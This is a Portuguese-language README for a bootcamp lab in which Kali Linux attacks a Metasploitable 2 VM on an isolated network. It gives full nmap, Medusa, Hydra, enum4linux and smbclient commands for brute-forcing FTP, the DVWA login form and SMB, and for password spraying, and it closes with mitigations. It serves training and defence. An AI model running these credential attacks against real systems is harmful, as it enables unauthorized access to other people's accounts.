# Laboratório Prático: Auditoria de Segurança, Força Bruta e Mitigação com Kali Linux e Medusa

> **Aviso de Uso Ético e Educacional:** Este projeto foi desenvolvido exclusivamente para fins educacionais, pesquisa e análise defensiva em um ambiente virtualizado isolado e controlado. A execução de códigos de monitoramento ou criptografia em sistemas sem autorização explícita é ilegal e antiética.

Este repositório documenta um projeto prático desenvolvido no contexto de um **Bootcamp de Cibersegurança**. O objetivo principal é simular cenários controlados de testes de invasão (Pentest) focados em ataques de força bruta, *password spraying* e enumeração de serviços utilizando o **Kali Linux** e a ferramenta **Medusa**, além de propor contramedidas e estratégias de mitigação defensiva.


## 🏗️ 1. Arquitetura e Configuração do Ambiente

O laboratório foi estruturado em um ambiente virtualizado isolado, garantindo segurança e controle total sobre os testes executados.

* **Hipervisor:** Oracle VM VirtualBox
* **Topologia de Rede:** Rede (*Host-Only* / *Host-Only*), isolando o tráfego da rede externa.
* **Máquina Atacante:** Kali Linux
  * **Função:** Execução de varreduras, enumeração e ataques simulados.
* **Máquina Alvo:** Metasploitable 2 (contendo serviços vulneráveis expostos e a aplicação DVWA)
  * **Função:** Alvo controlado para validação de vulnerabilidades.

```  
+-----------------------------------+             +-----------------------------------+
|            Kali Linux             |    Rede     |         Metasploitable 2          |
|         (Máquina Atacante)        |  Host-Only  |          (Máquina Alvo)           |
|  IP: 192.168.56.101 (Exemplo)     | <---------> |  IP: 192.168.56.102 (Exemplo)     |
+-----------------------------------+             +-----------------------------------+
```

## 📂 2. Estrutura do Repositório

```
📂 laboratorio-testes-invasao-medusa/
│
├── 📂 docs/                # Capturas de tela e evidências visuais dos testes
│	│
│	├── 📂 resultados/
│	│	├── varredura_porta.txt
│	│	├── force_brute_ftp_output.txt
│	│	├── force_brute_http_Medusa-output.txt
│	│	├── force_brute_http_Hydra_output.txt
│	│	├── enum4_alvo_output.txt
│	│	├── spray_output.txt
│	│	├── smb_null.txt
│	│	└── smb_msfadmin.txt
│	│
│	├── topologia-rede Atacante.png
│	├── topologia-rede Alvo.png
│	├── ftp-medusa.png
│	├── comparativo-force-brute-http-medusa-hydra.png		
│	└── login-autenticado.png				 
│
├── 📂 wordlists/           # Dicionários customizados utilizados nos ataques
│	├── usuarios_comuns.txt
│	├── usuarios_alvo.txt
│	└── senhas_fracas.txt
│
├── 📂 scripts/             # Scripts de automação dos comandos do desafio
│	└── automacao_desafio.sh
│
└── README.md               # Documentação principal do projeto
```

## 🎯 3. Cenários Práticos Executados

Cenário 1: Varredura por portas

- Serviço Alvo: Portas expostas e abertas, preferencialmente a 21 FTP.

- Objetivo: Descobrir se há portas com pontencial risco de ataque.

- Comando Utilizado:
```
nmap -sV -o docs/varredura_porta.txt -p 21,22,80,445,139 192.168.56.102
```
	
- Análise de Risco: Diversas portas expostas e abertas permitindo possiveis acessos indevidos.

Cenário 2: Ataque de Força Bruta em Serviço FTP (vsftpd)

- Serviço Alvo: FTP (porta 21) rodando uma versão vulnerável do vsftpd.

- Objetivo: Descobrir credenciais válidas testando combinações lista (wordlists) de usuários comuns contra uma lista de senhas comuns.

- Comando Utilizado:
```	
Wordlist Usuários:
echo -e "user\nmsfadmin\nadmin\nroot" | tee wordlists/usuarios_comuns.txt
	
Wordlist Senhas:
echo -e "password\nola123\n123456\nmsfadmin" | tee wordlists/senhas_fracas.txt
	
Ataque:
medusa -h 192.168.56.102 -U wordlists/usuarios_comuns.txt -P wordlists/senhas_fracas.txt -M ftp -t 4 | tee docs/resultados/force_brute_ftp_output.txt
```

- Análise de Risco: Serviços legados ou mal configurados que permitem autenticação via texto plano e carecem de limitação de tentativas tornam-se alvos fáceis para acesso não autorizado a arquivos confidenciais.

Cenário 3: Autenticação em Formulário Web (DVWA - Damn Vulnerable Web Application)

- Serviço Alvo: Aplicação web vulnerável hospedada no Metasploitable 2.

- Objetivo: Simular um ataque de força bruta voltado à camada de aplicação web através de requisições HTTP automatizadas.

- Abordagem 1 com Medusa: O módulo HTTP do Medusa permite mapear parâmetros específicos do formulário de login (como campos de usuário, senha e tokens de sessão estáticos) para validar credenciais em massa diretamente na interface web.

- Comando Utilizado:
```
medusa -h 192.168.56.102 -U wordlists/usuarios_comuns.txt -P wordlists/senhas_fracas.txt -M http \ -m PAGE:'/dvwa/login.php' \ -m FORM:'username="USER"&password="PASS"&Login=Login' \ -m 'FAIL=Login failed' -t 4 | tee docs/resultados/force_brute_http_Medusa-output.txt
```

- Análise de Risco: Na abordagem a cima, o Medusa se mostrou ineficaz pois resultou em falsos positivos

- Abordagem 2 com Hydra: Fazer multithreading em formulários web, URIs ou autenticações baseadas em cabeçalho (como Basic/Digest)

- Comando Utilizado:
```
hydra -L wordlists/usuarios_comuns.txt -P wordlists/senhas_fracas.txt 192.168.56.102 http-form-post "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" | tee docs/resultados/force_brute_http_Hydra_output.txt
```

- Análise de Risco: Páginas de autenticação web sem proteção contra bots, ausência de CAPTCHA e sem limitação de taxa (Rate Limiting) expõem sistemas a ataques automatizados de adivinhação de senhas.

Cenário 4: Ataque em Cadeia — Enumeração SMB e Password Spraying

- Serviço Alvo: Server Message Block (SMB - portas 139/445).

- Objetivo: Executar uma estratégia mista para evitar bloqueios de conta defensivos comuns em ataques tradicionais de força bruta.

	1. Enumeração: Mapear recursos e obter contas de usuário válidas no sistema.

	2. Password Spraying: Testar uma única senha amplamente utilizada (ex: password123) contra múltiplos nomes de usuários descobertos.

- Comandos Utilizados:

	- Enumeração via enum4linux:
```
all:
enum4linux -a 192.168.56.102 | tee docs/resultados/enum4_alvo_output.txt
		
userlist:
enum4linux -U 192.168.56.102 | grep -i "user:" | cut -d '[' -f 2 | cut -d ']' -f 1 | tee wordlists/usuarios_alvo.txt
```
-
	- Password Spraying via Medusa:
```
medusa -h 192.168.56.102 -U wordlists/usuarios_alvo.txt -P wordlists/senhas_fracas.txt -M smbnt -t 2 | tee docs/resultados/spray_output.txt
```
-
	- Testando acesso anonimo(nulidade) via smbclient:
```
smbclient -L "//192.168.56.102" -N | tee docs/resultados/smb_null.txt
```
-
	- Testando acesso autenticado via smbclient:
```
echo "msfadmin" | smbclient -L "//192.168.56.102" -U "msfadmin" | tee docs/resultados/smb_msfadmin.txt
```

- Análise de Risco: O password spraying é uma técnica evasiva perigosa porque evita disparar alertas de bloqueio por tentativas excessivas em uma única conta, distribuindo o risco por toda a organização.

## 🛡️ 4. Recomendações de Mitigação e Defesa

Para cada vulnerabilidade explorada nos cenários acima, as seguintes contramedidas corporativas devem ser aplicadas:

1. Políticas de Senhas Fortes e Complexas:

	- Exigir tamanho mínimo e variedade de caracteres (maiúsculas, minúsculas, números e símbolos).

	- Proibir o uso de senhas comuns presentes em wordlists públicas (ex: Top 1000 common passwords).

2. Implementação de Rate Limiting e Bloqueio de Conta:

	- Configurar políticas de bloqueio temporário de conta após um limite pequeno de falhas consecutivas (ex: 5 tentativas).

	- Utilizar ferramentas de proteção de perímetro e Web Application Firewalls (WAF) para mitigar rajadas de requisições HTTP.

3. Monitoramento e Detecção de Intrusão (IDS/IPS / SIEM):

	- Monitorar logs de eventos de segurança (Event Logs) em busca de padrões anômalos de conexões falhas repetidas por IP ou picos de requisições SMB.

	- Implementar soluções como Fail2ban em servidores expostos para banir temporariamente IPs com comportamento suspeito.

4. Atualização e Desativação de Protocolos Legados:

	- Substituir protocolos inseguros de transferência (como FTP padrão) por alternativas seguras e criptografadas (SFTP, SCP ou FTPS).

	- Desativar a enumeração anônima em serviços de diretório e compartilhamentos de rede.

👨‍💻 Autor
Projeto desenvolvido como parte do Bootcamp de Cibersegurança DIO, com foco em testes de intrusão defensivos, análise de vulnerabilidades e documentação técnica voltada para portfólio profissional.

